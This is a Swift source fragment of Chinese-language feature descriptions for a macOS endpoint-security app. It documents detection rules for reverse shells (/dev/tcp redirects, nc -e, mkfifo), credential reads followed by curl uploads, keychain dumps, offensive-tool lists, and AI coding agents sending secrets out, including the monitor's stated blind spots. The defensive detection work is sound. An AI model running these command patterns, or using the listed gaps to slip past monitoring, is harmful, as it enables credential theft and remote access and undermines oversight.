                • 前提：macOS 13 及以上，并在“完全磁盘访问权限”中允许 RoamSwitch。没有该权限时，窗口只会显示“无法使用执行记录：请在「完全磁盘访问权限」中允许 RoamSwitch（列表中没有时，用「+」添加 /Applications/RoamSwitch.app）”（或找不到 eslogger），不会改用持续轮询。启用记录之前、辅助程序启动之前的事件不会被记录。使用扩展时需要两样东西，两者齐备后才会工作：（1）在系统设置的“通用”→“登录项与扩展”中，在“端点安全性扩展”下打开“RoamSwitchESClient”（需要管理员密码；只批准的话，仍缺少完全磁盘访问权限）；（2）在系统设置的“隐私与安全”→“完全磁盘访问权限”列表中打开“com.tetsuharu.RoamSwitch.ESClient.systemextension”（扩展自己的条目，批准后会自动出现在列表中；需要管理员密码，打开后约 1 分钟内开始工作）；使用 eslogger 时，需要允许列表中的 RoamSwitch（应用的条目）。扩展不可用期间通过 eslogger 记录，窗口中会显示原因。
                • 关联规则（仅通知，默认保持安静，每条规则都有固定 ID 和 MITRE ATT&CK 技术编号）：浏览器/Office/邮件应用直接启动 Shell 或脚本解释器（exec.shell_from_app，T1059）；从 /tmp、/private/var/tmp、/var/folders 下的临时文件夹、/Users/Shared 或带隔离属性的位置运行未签名/临时签名的二进制文件（exec.untrusted_location，T1204.002）；将 curl/wget 传给 Shell 的 `sh -c` 单行命令，并伴有 IP 直连 URL、base64、eval、关闭 TLS 验证或浏览器作为父进程等加重因素（exec.pipe_to_shell，T1059.004）；`osascript -e` 把 do shell script 与 base64/eval 结合（exec.osascript_obfuscated，T1059.002）；`xattr -d com.apple.quarantine` 之后 15 分钟内运行该文件（exec.quarantine_stripped_then_exec，T1553.001）；launchd 从最近 24 小时内写入的 LaunchAgent/LaunchDaemon 启动未签名/临时签名的二进制文件（exec.launchd_untrusted_binary，T1543.001/.004）；在非 Shell 且非 Apple 签名的祖先进程之下运行 `security find-generic-password -w` 或 `dump-keychain`（exec.keychain_access，T1555.001）；osascript 以外的裸解释器执行内联的 `-c`/`-e`/`-Command` 单行代码，并将 base64/eval 与下载或类似 exec 的调用结合（exec.interpreter_inline_obfuscated，T1059）；设置了 DYLD_INSERT_LIBRARIES 的非 Apple 签名二进制文件被执行（exec.dyld_insert_libraries，T1574.006）；既非 RoamSwitch 自身也非 Apple 进程执行的 `tmutil deletelocalsnapshots`/`thinlocalsnapshots`（exec.ransomware_recovery_tampering，T1490）；命令行直接指定 RoamSwitch 放置的诱饵凭据文件（如 ~/.aws/credentials、~/.env.backup，内容中带有标记；真实文件不会匹配，通过库函数读取的情况由蜜罐令牌监视负责）（exec.honeytoken_path，T1552.001）。另有两条规则针对由脚本或 AI 智能体驱动的攻击工具链（例如 HexStrike AI 后端）：一个进程在 30 秒内用 which/type 连续查询 8 种以上不同的渗透测试工具（exec.offensive_tool_inventory，T1595），以及脚本运行时或 AI 编程智能体在 2 分钟内启动 3 种以上此类不同工具（exec.offensive_tool_burst，T1595）。人在终端里输入同样的命令不会被标记。在“终端”里正常输入的 `curl | sh` 不会被有意标记。 写在 `sh -c` 命令行中，或直接启动的 nc、ncat、socat 命令行中的反向 Shell（含绑定 Shell）形态也会被标记（exec.reverse_shell_argv，T1059.004）：携带 Shell 的 /dev/tcp、/dev/udp 重定向，把 mkfifo 管道接到 nc、telnet、openssl s_client 或 ssh 的形态，`nc -e <Shell>`，socat 的 exec:<Shell>，以及通过管道交给 Shell 的 openssl s_client。`echo > /dev/tcp/host/22` 这类端口探测，以及仅在文字中提到这些命令的内容不会被标记。
                • 服务账户启动的 Shell（exec.shell_from_service，T1505.003）：当 Web 服务器或应用服务进程（httpd、nginx、php-fpm、java、tomcat、gunicorn、uwsgi、node 等）以服务账户（macOS 自带 Apache 的 `_www`、MacPorts 的 `www` 等）直接启动 Shell（sh、bash、zsh 等），或 python、perl、ruby、node 的 -c / -e 单行命令时发出通知。这是 Web Shell 执行命令时的典型形态。账户和服务进程两者都符合才会检测，因此以自己的账户运行的开发服务器、apachectl、brew services 和 cron 不会通知。要添加账户，请运行 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "名称,名称"`，然后重启应用，或先关闭再重新开启进程执行记录（设置只是向列表添加，`_www` 不会被移除）。`_mysql`、`_postgres` 等数据库账户不在默认范围内，因为数据库自身会启动 Shell（例如 archive_command）。不启动程序、直接在 Web 服务器进程内部执行代码的 Web Shell 无法检测到。之后 RoamSwitch 以“检测设置在应用之外被更改”向您确认时，请按“使用更改”；在此之前仍使用原来的值。
                • AI 编程代理之下向外发送的数据（exec.agent_sensitive_send 和 exec.agent_sensitive_then_send，T1048）：当 AI 编程代理（claude、codex、gemini、opencode、aider、goose、cursor-agent、openclaw、qwen、crush）启动的传输程序发送了不应离开这台 Mac 的文件（SSH 与云密钥、.env 文件、代理自身的登录文件、浏览器数据、Shell 历史；不含 .env.example、公钥和 .pem 文件），或参数中带有疑似机密的值时，发出通知。传输程序包括带正文或上传的 curl 和 wget、scp、sftp、rsync、rclone、s3cmd、mc、写入 s3:// 的 aws s3 cp/mv/sync 和 aws s3api put-object、写入 gs:// 的 gsutil 与 gcloud storage、az storage blob upload、nc、ncat、socat、telnet 和 ftp。发送文件为高严重度（弹出横幅）；仅有疑似机密的值为中（只记录）。第二条规则（中）：同一代理之下的命令读取了此类文件，且 5 分钟内出现发送，即使发送命令没有写出文件名（cat ~/.aws/credentials 之后 curl -d @-）也会通知。Authorization 头不算泄露，普通的 curl GET 也不算发送。局限：只能看到代理作为进程启动的命令。代理自身的文件读取、发送给模型提供方的内容、git push、自行打开套接字的脚本运行时（python -c、node -e）都看不到；拆分或编码后的参数可能绕过检测；进程名为 node 的代理无法识别。仅通知，不会隔离网络。
                • 没有终端的 ssh 隧道（exec.ssh_remote_forward，T1572）：当 ssh 请求远程（-R、RemoteForward）或动态（-D、DynamicForward）转发，且该进程没有终端（macOS 报告没有控制终端）或由 launchd 直接启动时，以中严重度通知(此规则在中严重度下也会显示横幅;不会触发 Air-Gap 或端口阻断)。远程转发会让外部的人通过这台 Mac 自己建立的连接，进入这台 Mac 或其后面的网络；只阻止入站连接的防火墙看不到它。在终端中由人输入的 ssh -R 有终端，不会通知。本地转发（-L）不在范围内。局限：ssh 以外的隧道（chisel、frp、ngrok 等），以及只写在 ~/.ssh/config 中的 RemoteForward（不出现在命令行中），此规则看不到。从其他机器通过 SSH 登录这台 Mac 的人所请求的 -R，不会在这台 Mac 上启动程序，因此此规则看不到；端口异常防护(Pro)会根据该会话进程(sshd-session)打开的监听(包括 127.0.0.1 上的)发出通知。
                • AI 代理之下反复执行同一操作(exec.agent_repeat，T1059；需手动开启，默认关闭)：当 AI 编程代理之下在短时间内多次执行同一类操作时，以中等严重度通知。只统计 ssh、sudo 或 doas、访问其他主机的 curl 或 wget、读取凭据文件和 git push；同一操作指忽略大小写、空白和数字后，程序名与参数相同(`ssh web01` 与 `ssh web02` 视为同一个)。统计的是同一操作，而不是失败：不会检查每次是否成功。开启方法：`defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`；次数(3 到 1000，默认 6)为 `RoamSwitch.ExecRule.AgentRepeatCount`，时间窗口秒数(30 到 86400，默认 600)为 `RoamSwitch.ExecRule.AgentRepeatWindowSecs`。然后重启应用，或先关闭再重新开启进程执行记录。反复的测试或构建等普通循环不会被统计，但向多台主机部署，或等待远程任务的循环，在数量上属于同一操作，会发出通知。仅通知，不会进行隔离。之后 RoamSwitch 以“检测设置在应用之外被更改”向您确认时，请按“使用更改”；在此之前仍使用原来的值。
                • 非 Apple 的程序冒用 Apple 程序的名称或签名标识符运行(exec.name_masquerade，T1036)：签名标识符以 com.apple. 开头，但既不是 Apple 平台二进制文件，也不是 Apple 自己的团队签名；或者名称与系统进程(launchd、WindowServer 等)相同的文件在系统位置之外运行时通知(未签名或 ad-hoc 签名为高，否则为中)。系统文件夹、/Applications、/usr/local 和 /opt/homebrew 中不判定。
                • 相同检测的重复：同一规则、同一程序、同一父进程的检测，从第一次起 5 分钟内不再通知。仍会记录，并在事件时间线中加上「（5 分钟内相同检测的重复，未通知）」保留。这 5 分钟内，同一检测最多保留 20 条。
                • 通知：一条通知（Pro）加上事件时间线中的一条记录（来源 execRecorder，处置“仅通知”）。通知本身绝不会触发 Air-Gap 等隔离。
                • 存储：分段的 JSON Lines，位于 /Library/Application Support/RoamSwitch/exec_log（仅 root 可读：0700/0600，因为命令行可能包含机密；应用、查看器和 MCP 服务器只能通过特权 Helper 读取），默认 200 MB·14 天（可更改；磁盘剩余空间超过 5% 且超过 1 GB 时，最近 72 小时的记录最多保留到该大小的 4 倍），崩溃安全的轮转。各分段以哈希链相连，可发现被删除、编辑或截断的分段（“验证哈希链”）；这是篡改检测，而非篡改防护。不会记录环境变量，但命令行参数中可能包含敏感信息。
                • 负载控制：有界队列，过载时丢弃最旧的行（计数并显示），指数退避重启，关闭后 eslogger 会被完全停止。
                • exec.offensive_tool_inventory 与 exec.offensive_tool_burst 的攻击工具名单新增了 chisel、ligolo、ligolo-ng、suo5、stowaway、iox、venom、mimikatz、certipy、rubeus、kerbrute、bloodhound、sharphound、sliver、havoc、godzilla、behinder、antsword、weevely、fscan、gogo、ehole、oneforall、ksubdomain、dnsx、subzy、tlsx、cdncheck 以及 impacket 系列工具。frp、nps、ngrok、ssh 日常也会使用，因此未加入。 exec.offensive_tool_burst 现在也覆盖可执行文件位于 /Users、/tmp、/private/tmp、/var/folders 等位置的程序（用 Go 或 Rust 编写、自己运行这些工具的智能体）。从终端、ssh、login 启动的程序仍不在范围内。
                • 查看与导出：菜单 → 恶意软件防护 →“进程执行记录…”（搜索、进程树、导出为 JSON Lines）。MCP 工具 `search_exec_events` 和 `get_process_tree`（Pro，只读）。 输出安全：进程路径、参数和签名ID可被攻击者任意构造，因此这些工具会去除控制字符、将每个字符串限制在300个字符以内、把已知的密钥格式和带密钥名称的参数值屏蔽为 ****，并在JSON之后追加第二个文本块，标明其为不可信的外部数据。搜索词（`query`）同样只与已屏蔽的命令行进行匹配（被屏蔽的值无法通过搜索找到），长度至少为3个字符，且带搜索词的查询按会话限制频率，因此无法借助搜索逐字符探测密钥。应用自带的查看窗口则会对您自己的日志进行全文搜索。
                """,
                recommendation: "如果需要用于事件排查的执行历史，可以启用，并请先在“完全磁盘访问权限”中允许 RoamSwitch。请把通知当作需要在日志中核实的线索，而不是入侵的证据。"
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "监控新增自动启动注册（LaunchAgent / LaunchDaemon） (Pro)",
                summary: "实时监视新的 LaunchAgent / LaunchDaemon 注册，检测直接启动 Shell 或脚本解释器的注册，以及注册了签名无效的可执行文件的情况，并发出通知。此外，在 shell 启动文件等会自动运行的位置出现可疑行时，也会通知。",
                details: """
                • 监视对象：通过 FSEvents 监视 `~/Library/LaunchAgents`、`/Library/LaunchAgents`、`/Library/LaunchDaemons`（约 1.5 秒防抖）。
                • 判定：近年来的信息窃取类恶意软件会让经过正规签名的 `/bin/bash` 或 `/usr/bin/osascript` 执行以 Base64 隐藏的脚本来实现持久化。由于解释器本身的签名是正确的，因此无论签名如何，直接启动原始解释器的注册都会被视为可疑，并用静态特征检查脚本参数。签名无效或未签名的可执行文件同样在检测范围内。Homebrew services 的包装程序除外。
                • 仅检测：由于不使用 EndpointSecurity 权限（entitlement），无法阻止 plist 的写入本身。会在写入后约 1.5 秒内完成判定并通知。
                • 另外监视的位置（会自动运行的地方）：shell 启动文件（`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`）、`~/.ssh/rc` 和 `/etc/ssh/sshrc`、定期脚本（`/etc/periodic/{daily,weekly,monthly}`、`/usr/local/etc/periodic/*`、`/etc/{daily,weekly,monthly}.local`，仅在存在时）、存放 git 钩子的文件夹（`~/.git-templates/hooks`、`~/.config/git/hooks`、主文件夹下最多四层的工作副本（最多 400 个）的 `.git/hooks`，以及 `core.hooksPath` 指向的文件夹；只看有执行权限的钩子，不看 `*.sample`；Desktop、Documents、Downloads、Library 内不搜索，已注册的项目文件夹除外；`.git` 是文件的子模块和链接的 worktree 会追到真正的 git 目录（`.git/modules/<名称>/hooks`，或链接的 worktree 共用的主仓库 `.git/hooks`），共用的文件夹只看一次；工作副本超过 400 个时，超出部分不看，`get_guard_status` 中的 persistenceMonitor 会变为 partial，其 readers 的 `scopeLimited` 为 true）、登录/退出钩子（`/Library/Preferences/com.apple.loginwindow.plist` 中的 LoginHook / LogoutHook），以及文件夹操作脚本（`~/Library/Scripts/Folder Action Scripts` 和 `/Library/Scripts/Folder Action Scripts`；已编译的 AppleScript 用 osadecompile 读取，`.scptd` 包不读取）。每 5 秒检查一次；第一次只记录已有内容，不通知。不涵盖 `emond`。
                • Python 启动文件：也会检查 Python 每次启动时自行执行的文件，即 Python 自身 site 文件夹以及主文件夹下虚拟环境（向下查找 4 层，每分钟重新查找一次，不含 Desktop、Documents、Downloads、Library）中的 `.pth` 文件、`sitecustomize.py`、`usercustomize.py`，以及 `.pth` 从同一文件夹导入的模块。仅当代码读取三种以上凭据存放位置、解码后直接执行、下载后直接执行或呈反向 shell 形态时才会通知，隐藏字符串的代码看不到。
                • 判定（上述位置）：只通知形式为反向 Shell、解码后直接执行、下载后直接执行、或运行临时文件夹（`/tmp`、`/var/folders` 等）中程序的行。新增普通行不会通知。shell 启动文件、`~/.ssh/rc` 和 git 钩子由所有者频繁编辑，因此原本就有的可疑行不会再次通知，只通知新增的行。登录/退出钩子只要被设置就会通知。
                • 默认值：Pro 版默认开启。可在菜单「恶意软件防护」→「监控新增自动启动注册(LaunchAgent/Daemon) (Pro)」中切换。
                """,
                recommendation: "收到陌生的自动启动注册通知时，请检查通知中显示的 plist 内容，若无印象请删除。如果是刚安装正规应用，则无需担心。如果是启动文件等的通知，请查看通知中显示的那一行，没有印象就删除它。"
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "监视 Web 服务器工作进程的异常终止(Pro)",
                summary: "当 nginx、Apache 或 PHP-FPM 的工作进程在短时间内反复崩溃时发出通知。主进程会重新创建工作进程,所以其他监视看不到。",
                details: """
                • 监视对象:nginx、Apache 和 PHP-FPM(Homebrew 和 macOS 自带)的错误日志,以及 nginx 和 PHP-FPM 配置中的 `error_log`。每 5 秒只读取新增的行。
                • 判断:5 分钟内 3 次因崩溃信号(SIGSEGV、SIGABRT、SIGBUS、SIGILL、SIGFPE)而终止。SIGKILL 等不计入。
                • 仅通知:每台服务器每小时最多一次,不会停止或封锁任何内容。
                • 默认:Pro 下开启。
                • 状态:没有开关,随应用启动而开始。正在跟踪的日志数量显示在菜单“Web Shell 检测规则设置…”窗口中。没有可跟踪的日志时(例如没有运行 Web 服务器的 Mac)什么也不监视,`get_guard_status` 中的 webWorkerCrashWatch 为 off(原因 log_not_found)。通知仅限 Pro 版。
                • 日志轮替：日志被换成另一个文件、变短或被清空后重新写入（copytruncate）时，从开头读取新内容。即使 copytruncate 之后又写得比上次的位置更长，也会用开头 256 字节的哈希分辨出来。
                """,
                recommendation: "请用 `grep signal` 查看错误日志,并在访问日志中查找同一时间、每次崩溃之前的请求。同时请确认 nginx、Apache 是否有尚未应用的安全修复。"
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Docker 特权容器与 docker.sock 挂载检测 (Pro·默认关闭)",
                summary: "在新容器启动时，检测以 `--privileged` 启动的容器或挂载了 `/var/run/docker.sock` 的容器等可能导致容器逃逸的危险 Docker 配置，并发出通知。",
                details: """
                • 工作方式：每 20 秒通过 `docker ps` 仅检查新启动的容器，并用 `docker inspect` 检查其配置。由于使用与 Linux 版相同的判定格式，两个操作系统会检测相同的条件。
                • 仅通知：这属于危险的「配置」而非已确认的入侵（例如有意以特权模式运行监控代理等正当用途），因此不会自动阻断。
                • 默认关闭：大多数用户不使用 Docker，因此即使在 Pro 版中默认也是关闭的。
                • 测试：通过菜单中的「⚠️ Docker 风险检测模拟（验证运行）…」，无需使用 Docker 即可确认通知路径。
                • Exegol（渗透测试环境）的容器：因特权等原因被检测到的容器，如果带有 `org.exegol.*` 标签或使用 Exegol 官方镜像（`registry.exegol.com/exegol`、`nwodtuhs/exegol`），通知中会多一句说明。仅仅是 Exegol 容器本身不会触发通知（很多人是有意启动的）。
                • 看不到的内容:开启时已在运行的容器不会被检查。每 20 秒检查一次,所以在两次检查之间启动又结束的容器看不到。docker 没有响应期间(Docker Desktop 已停止或未安装)什么也检测不到,菜单项会带有 ⚠️ 和原因。
                """,
                recommendation: "如果在开发中使用 Docker，建议启用此功能以尽早发现容器逃逸风险。"
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "反向Shell实时检测 (Pro)",
                summary: "每隔几秒检查已登录用户的Shell或解释器的输入输出是否变成了通往外部服务器的TCP连接，并在疑似反向Shell时发出通知。仅限Pro版，默认开启。",
                details: """
                • 打开方式：通过菜单栏项“🐚/✅ 持续监视反向Shell (Pro)”切换。
                • 原理：每4秒用 libproc 读取进程列表以及各进程打开的文件描述符。不运行 lsof 等外部命令，也不读取连接的内容。安装了 RoamSwitch 网络扩展时,扩展一发现对外的 TCP 连接,就会立即只检查持有该连接的进程。每 4 秒一次的检查照常运行,没有扩展时也一样。
                • 检测的形式：(1) Shell或解释器（sh、bash、zsh、python、perl、ruby、php、node 等）的输入（0号）和输出（1号）是同一个已建立的对外TCP连接（如 `bash -i >& /dev/tcp/H/P 0>&1`，或用 dup2 接管套接字的 Python 单行命令）。(2) nc、ncat、socat 通过 `-e`、`--exec` 或 `exec:` 把另一个程序接到连接上。(3) 在 nc 旁边，由同一父进程启动了输入输出均为管道的 Shell（使用 `mkfifo` 的循环；Mac 自带的 nc 没有 `-e`，所以会用这种形式）。
                • 监视的对端：默认仅限公网地址。家庭局域网、Tailscale（100.64.0.0/10）和容器不在监视范围内，以免远程开发和 ProxyCommand 造成误报。打开菜单项“反向 Shell 检测：也检测本地网络内的连接对象”（或 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`）后，这些也会被监视；环回地址始终不监视。
                • 对外连接的判定：由监听端口接受的连接，或本地端口小于 49152 的连接，不视为反向Shell。
                • 通知条件：只有连续两次扫描都看到同一状态才会通知，每个进程只通知一次。同名程序连接同一对端的通知，每15分钟最多一次。
                • 仅通知：不会自动结束进程，也不会切断网络。
                • 局限：应用读取已登录用户自己的进程，其他账户（包括 root）的进程由 root 辅助程序读取。比应用旧的辅助程序不会被询问，此时看不到 root 权限的进程。名称不在列表中的程序不在监视范围内；连接到私有地址的情况，在上述菜单项关闭时也不在监视范围内。只写在脚本文件里的反向Shell，在连接之前看不到。
                • 允许列表：对于认识的程序，可通过菜单“将最近的反向Shell检测加入允许列表…”以“名称@目标”的形式添加。
                • 进程执行记录器（feat_exec_recorder）的 `exec.reverse_shell_argv` 在进程启动时检测命令行中写出的形式；本功能检测连接之后的实际状态。
                • 失去 Pro 授权后会自动关闭。
                """,
                recommendation: "收到通知后，请确认程序路径和父进程。如果没有印象，请先结束该进程并断开网络，再进行调查。"
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "网络设置变化监控（防伪造DHCP与WPAD，Pro）",
                summary: "把所连网络分发的DNS服务器、路由器和代理自动配置（PAC），与同一网络之前的状态相比较，有差异就通知。这是伪造DHCP服务器或WPAD中间人攻击的线索。仅限Pro版，默认开启。",
                details: """
                • 打开方式：通过菜单栏项“🌐/✅ 监视网络设置变化 (Pro)”切换。
                • 原理：接收macOS系统配置存储（SCDynamicStore）的变化，等待几秒后，读取有线和Wi-Fi（en 接口）的DNS与路由器。不使用外部命令，也不产生网络通信。
                • 比较对象：Wi-Fi 以名称（SSID）区分网络；读不到名称时以及有线连接，以路由器的硬件地址区分。第一次见到的网络只会记住，不会通知。
                • 会通知的变化：(1) 该网络上从未见过的DNS服务器（路由器自身的地址、众所周知的公共DNS以及RoamSwitch的安全DNS除外）。(2) 从未见过的路由器和从未见过的DNS服务器同时出现，这是伪造DHCP服务器分发的形式，通知会建议您在不清楚原因时停止使用该网络。(3) 来自从未见过的主机的代理自动配置（PAC）。(4) “自动发现代理”（WPAD）新近被开启。路由器自身的地址只有在该路由器已知时才会被排除。如果路由器本身是新的，并且把自己的地址也作为DNS服务器分发，则按新路由器加新DNS服务器处理，显示同样的通知。
                • 不会通知的情况：只有路由器变化时仅作记录（更换很常见，网关变化由网络历史和ARP监控负责）。VPN、Tailscale 等隧道（utun 等）不在读取范围内。保存在服务设置中的DNS（由本人、配置描述文件或RoamSwitch的安全DNS设置）不是网络分发的，因此不与网络的历史比较（见下一条）。DNS-over-HTTPS 描述文件不会出现在这里。在出现过三个以上路由器的网络（校园或公司等每个地点子网不同）中，新路由器被视为正常。
                • 已保存的 DNS：有线或 Wi-Fi 服务的已保存设置里出现以前没有的 DNS 服务器时（由 `networksetup -setdnsservers` 或系统设置的“网络”面板写入），会发出一次较弱的通知。路由器自身的地址、环回地址、广为人知的公共解析器、RoamSwitch 的安全 DNS，以及该服务以前保存过的内容不在此列。无法判断是谁写入了已保存的设置，所以你自己改的也会是同样的通知；在菜单中接受后，会记录为已知。监视开始后的第一次读取，以及第一次见到的服务，只做记录。隧道（utun 等）的服务不读取。
                • 接受：相同内容的通知只发送一次。对于知道原因的变化（例如更换路由器），请在菜单中选择“将网络设置的基准更新为当前状态…”，把当前状态记录为该网络的正确状态。不会自动接受。
                • 与审计的关系：审计项“代理自动发现 (WPAD / PAC)”（proxy_autodiscovery）检查此刻 WPAD 或网络指定的 PAC 是否生效。
                • 仅通知：不会修改设置，也不会阻断任何内容。
                • 局限：伪造的DHCP服务器本身看不到，只能从结果的差异中找线索。分发与之前相同的DNS和路由器的伪造服务器无法发现。macOS 没有 LLMNR。macOS 有 NetBIOS 名称服务（netbiosd），但不监视其应答是否被篡改。mDNS（Bonjour）是按设计工作的功能，不作为检测对象。
                • 失去 Pro 授权后会自动关闭。
                """,
                recommendation: "收到通知后，请确认网络名称以及显示的DNS服务器或路由器。如果更换过路由器或运营商，请接受；如果没有印象，请停止使用该网络。"
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "浏览器凭据访问监控 (Pro,默认关闭)",
                summary: "当浏览器以外的程序读取浏览器保存的密码或 Cookie 文件时通知您。仅限 Pro,默认关闭,只通知。备份程序这类您认识的程序可以设为例外。",
                details: """
                • 打开方式:菜单项「浏览器凭据访问监控 (Pro)」。即使有 Pro,默认也是关闭的。谁打开了文件由 Endpoint Security 扩展得知;没有扩展时,改为自己监视文件的变化,事后用 lsof 查找程序,所以有时无法确定是哪个程序。
                • 监视对象:Chrome、Brave、Edge、Vivaldi、Chromium、Arc、Opera 和 Opera GX 的已保存密码和 Cookie 文件(Login Data、Cookies),Firefox 的 logins.json、key4.db、cookies.sqlite,以及只有在 macOS 允许 RoamSwitch 读取该文件夹时才监视的 Safari Cookies.binarycookies。浏览器自己的读取不通知。
                • 通知内容:写明存储位置、程序(完整路径和 PID)、它的父进程和命令。不认识的程序的读取,可能是窃取凭据的恶意软件(MITRE T1539)。只通知,不会切断网络。
                • 例外(Pro):rsync、restic、Carbon Copy Cloner 这类备份程序按设计就会读取这些文件。使用通知上的按钮,或在菜单项「已停止的浏览器凭据通知…」中输入,即可设为例外。条目是签名的团队 ID(该开发者的所有程序,签名必须有效)或程序路径(仅该路径;路径不带签名,所以之后放在同一路径的其他文件也会匹配)。条目没有期限。列表最多 64 条,通知上的按钮每天最多能停止 20 条。窗口里的「恢复所有已停止的通知」可以清空列表。
                • 通用工具没有按钮:关于 sh、python、curl 这类 shell、解释器或网络工具的通知不显示按钮,因为设为例外会隐藏通过它运行的所有脚本。这类例外只能在窗口中输入来添加。
                • 例外访问的处理:不显示横幅,也不产生通知历史条目。它会作为信息(「由用户设为例外」)记入安全活动记录(`get_incident_timeline`,source 为 browserCredentialWatch),不会出现在 `get_browser_credential_watch_status` 的 `recentEvents` 中。监控保持开启,并算作正在运行。
                • MCP:`get_guard_status` 的 `browserCredentialWatchGuard` 项带有 `userExclusionCount` 和 `userExclusions`(kind、value、developerName、addedAt、source),只读。无法通过 MCP 添加例外。`source` 表示该条目的添加方式(通知上的按钮或手动输入)。旧版本保存的条目没有此字段。
                """,
                recommendation: "如果不是您自己装的程序,请把通知当作真实情况:查明程序的来源,结束它,并更改该浏览器中保存的密码。只把您有意安装的程序(例如备份工具)设为例外。"
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresZhHansAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "重要系统文件篡改监控（Critical Path FIM） (Pro)",
                summary: "记录 sudoers、SSH 配置、PAM、hosts 等在正规系统更新或应用安装中几乎不会改变的重要文件的 SHA-256 基线，检测修改、删除和新增并发出通知。",
                details: """
                • 对象：`/etc/sudoers`、`/etc/sudoers.d/` 下的文件、`/etc/pam.d/` 下的文件、`/etc/ssh/sshd_config`、`/etc/ssh/sshd_config.d/` 下的文件、`/etc/hosts`、root 的 `~/.ssh/authorized_keys`。由于只有 root 权限才能读取，哈希由特权辅助程序计算。
                • 检测时机：通过 `/etc`、`/etc/pam.d`、`/etc/ssh` 的 FSEvents 近乎实时地重新扫描，并以每小时一次的定期扫描弥补遗漏。
                • 基线：记录首次扫描时的状态。检测到的变更和删除不会自动采用为新基线，因此在人工确认之前会一直保持检测状态（同一状态不会重复通知，再有变更会再次通知）。`/etc/ssh/sshd_config.d/` 下文件的新增和删除，通知一次后反映到基线。sudoers、sudoers.d、PAM（`/etc/pam.d/`）和 root 的 authorized_keys 属于受保护检测：包括新增和删除在内都不会自动纳入，重复通知的抑制和维护时段也不会拦下其通知（feat_automation_safety）。为 sudo 启用 Touch ID 时创建的 `/etc/pam.d/sudo_local` 也只通知一次，在纳入之前保持检测状态。macOS 更新后 PAM 文件发生变化时，通知中会注明。 要接受这些更改，请使用「恶意软件防护」→「将重要文件的基准更新为当前状态…」，会先列出差异。
                • 监控停止警告：连续 3 次无法连接辅助程序时，会通知篡改检测未在运行。
                • 补充：在链接保护以 hosts 回退方式运行期间，RoamSwitch 自身可能会改写 `/etc/hosts` 的托管区段。LaunchAgent / Daemon 由 feat_persistence_monitor_guard 负责。
                • 默认值：首次激活 Pro 许可证时自动开启。菜单「恶意软件防护」→「定期监控重要系统文件是否被篡改 (Pro)」。
                • SSH 线索：通知会附上同一时间段（自变更前 30 分钟起）通过 SSH 登录的会话（来源、账户、认证方式、是否仍在连接）。这只是时间重合带来的线索，无法确定是否是该会话改动了文件（本 Mac 不会记录是哪个进程写入的）。没有发现 SSH 登录时，也会如实写明。
                """,
                recommendation: "收到通知后，请确认是否为您自己进行的操作（如 `sudo visudo` 或修改配置）。若无印象，请立即检查相应文件的内容，并考虑更改密码。"
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Mac 安全日志审计（手动·模板异常检测·复制供 AI 咨询）",
                summary: "从 macOS 统一日志中提取并分析 sudo 失败、SSH 连接、Gatekeeper 拦截、XProtect 检测和认证事件，同时列出新出现的日志模式和频率激增（模板异常）。免费版即可使用。",
                details: """
                • 打开方式：菜单「Mac 安全综合诊断」→「📜 Mac 安全日志审计…」，或 MCP 工具 `audit_security_logs`。
                • 时间范围：过去 24 小时 / 过去 3 天 / 过去 7 天。
                • 汇总卡片：Sudo 失败、SSH 连接、Gatekeeper 拦截、XProtect 检测、模板异常。可按类别筛选和搜索。
                • 模板异常检测：将 IP 地址、十六进制地址、数值等可变部分屏蔽后对日志进行模式化，提取本 Mac 上首次出现的模式（[新增]）以及明显偏离以往出现频率的激增（[激增 z=…]，z 分数 3 以上）。每种模式的频率在观测 3 次后完成学习，之后不再对常态化的模式发出通知。
                • 通俗判定：本机内基于规则的助手会显示面向非专业人士的结论和具体的检查事项（不使用外部 API）。
                • 输出：「复制报告」「复制供 AI 咨询的材料」（将可粘贴到 Claude 或 ChatGPT 的提问文本与日志一并复制，RoamSwitch 不会发送任何内容）、「导出 CSV (Pro)」。
                """,
                recommendation: "当可疑通知持续出现或感觉 Mac 行为异常时运行，确认是否有 XProtect 检测或 Sudo 失败的激增。"
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "定期日志审计 (Pro)",
                summary: "每小时在后台运行一次日志审计。只通知种类和处理方式都明确的日志，例如认证失败和权限变更；无法判断种类的统计异常不会通知，只记录在通知历史中。",
                details: """
                • 运行间隔：每小时分析最近一小时。启用约 10 秒后进行首次扫描，但这次包含应用自身的启动日志，因此只学习，不通知。
                • 会通知的种类：sudo 被拒绝（密码错误等）、SSH 登录失败与成功、管理员认证失败、隐私权限被重置、Gatekeeper 拦截、内核警告（panic、watchdog）、磁盘和文件系统错误、应用反复崩溃（同一应用在一次分析中 3 次以上）。严重程度按种类固定，不随统计值的大小而变化。
                • 通知内容：依次为结论、处理方式、原因，然后是相关进程及其签名、首次出现时间、同类日志过去的频率，以及显示这些日志的 `log show` 命令。
                • 只记录在通知历史中：以管理员权限运行（如管理员认证成功）。无法判断种类的新模式和频率激增，合并为“日志审计：无法分类的新模式：N”一条记录，不发通知。
                • 与手动审计的关系：与手动的“Mac 安全日志审计”以及 MCP 的 `audit_security_logs` 共用同一套分析和学习数据。定期日志审计运行期间（设置已开启且 Pro 有效），通过 MCP 的审计只检查并回答，不更改学习数据，也不更改通知历史。MCP 先发现的内容，下一次定期日志审计仍会通知您。
